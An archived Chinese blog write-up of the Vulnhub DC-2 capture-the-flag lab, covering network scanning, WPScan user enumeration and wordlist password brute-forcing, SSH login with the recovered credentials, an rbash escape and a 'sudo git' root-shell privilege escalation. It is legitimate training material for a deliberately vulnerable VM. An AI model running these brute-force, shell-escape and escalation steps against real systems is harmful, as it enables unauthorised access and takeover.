---
title: Vulnhub-DC-2
author: Y0n3er
blog_name: Y0n3er's Blog
blog_url: https://y0n3er.github.io/
source_url: https://y0n3er.github.io/2023/05/Vulnhub-DC-2
published_at: '2023-05-07'
archived_at: '2027-01-02'
category: 10-ctf-writeups
tags: []
summary: 环境搭建下载地址：https://www.vulnhub.com/entry/dc-2,311/下载完后就一个ova文件，Vmware打开就行 flag–1老步骤，扫描存活IParp-scan -l通过mac地址判断IP为192.168.75.134nmap查看全部端口，-v为查看版本号nmap
  -A -p- -v 1...
license: 版权归原作者所有
content_hash: sha256:ee4b571437c2f50d589b08a0df0d1e22890b7af4314568db50434246f6f2aaee
---

> **原文标题**：Vulnhub-DC-2
> **作者 / 博客**：Y0n3er（[Y0n3er's Blog](https://y0n3er.github.io/)）
> **原文链接**：<https://y0n3er.github.io/2023/05/Vulnhub-DC-2>
> **发布日期**：2023-05-07 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 环境搭建

下载地址：<https://www.vulnhub.com/entry/dc-2,311/>
下载完后就一个ova文件，Vmware打开就行

## flag–1

老步骤，扫描存活IP
`arp-scan -l`
通过mac地址判断IP为192.168.75.134

![image-20230507182024787](./images/01.webp)

nmap查看全部端口，-v为查看版本号
`nmap -A -p- -v 192.168.75.134`
有一个80端口，还有一个7744放了ssh

![image-20230507182437450](./images/02.webp)

访问IP的时候发现访问失败，并且重定向到域名`dc-2`原因为本地无法解析域名，所以需要编辑/etc/hosts文件，添加靶机IP地址及对应域名

```
vim /etc/hosts
192.168.75.134  dc-2
```

![image-20230507182457099](./images/03.webp)

由于是在kali下写入所以只能在kali下访问，然后在页面找到flag1

![image-20230507182506788](./images/04.webp)

然后根据提示下一个flag要使用kali下的cewl，并且需要登录，所以待会儿要扫一下目录

## flag–2

先使用cewl生成一下密码字典
`cewl dc-2 -w dict.txt`
然后使用WPscan枚举一下用户
`wpscan --url dc-2 --enumerate u`

![image-20230507182519333](./images/05.webp)

得到三个用户，然后使用一开始生成的字典进行爆破
`wpscan --url dc-2 --passwords dict.txt`
得到两个账号的密码

![image-20230507182535717](./images/06.webp)

```
Username: jerry, Password: adipiscing
Username: tom, Password: parturient
```

然后扫一下后台`dirb http://dc-2/` 得到登录地址为/wp-admin，利用账号登录找到flag2

![image-20230507182547769](./images/07.webp)

## flag–3

然后利用一下之前扫的ssh服务，用tom的账号登一下
`ssh tom@192.168.75.134 -p 7744`密码就是之前那个密码，然后ls可以看到flag，但是这里做了rbash限制，最终使用vi打开得到flag3

![image-20230507182601203](./images/08.webp)

## flag–4

根据flag3提示切换到另一个用户，但是这里用不了su命令，用了rbash包裹得绕过一下
先简单看一下rbash是什么

### rbash

rbash(The restricted mode of bash),也就是限制型bash；是平时所谓的 restricted shell的一种，也是最常见的 restricted shell（rbash、ksh、rsh等）渗透中遇到restricted shell是一件很烦人的事，总有有一种束手束脚的感觉；下面我们就来看看如何突破它。

### 0x01、rbash中的限制（正因为有这些限制我们才要突破它）

- 不能使用cd命令（意味着不能更改目录）
- 不能设置或取消环境变量：SHELL， PATH， ENV， BASH_ENV
- 导入功能受限
- 指定包含参数’/‘或’-‘的文件名(即命名中不能包含 ‘/ ‘ 或’-‘)
- 不能使用使用 >，>|， <>， >&， &>， >> 等重定向操作符
- 不能使用’set + r’或’set + o’关闭
  从上边这些限制可知rbash的存在是为了提高安全性，但是严重影响了我们在目标机器上的信息收集，以及常用的反弹shell(大部分需要用到重定向符)
  这里绕过方法很多，我直接用wp的方法

  ```shell
  BASH_CMDS[a]=/bin/sh  #调用/bin/sh命令解释器
  a
  /bin/bash   #使用bash命令解释器
  export PATH=PATH:/bin:/sbin:/usr/bin:/usr/sbin  #设置环境变量
  ```

  ![image-20230507182618182](./images/09.webp)

  切换成功，然后进入jerry目录下得到flag4

  ![image-20230507182628216](./images/10.webp)

## flag–5

通过flag4提示使用git提权

```
sudo -l    #查看可以使用root权限无密码的命令，有git命令
sudo git -p help #强制进入交互状态
!/bin/bash #打开一个用户为root的shell

法2：
sudo git help config #在末行命令模式输入
!/bin/bash 或者 !'sh' #打开一个用户为root的shell
```

提权成功，拿到最后一个flag

![image-20230507182637547](./images/11.webp)
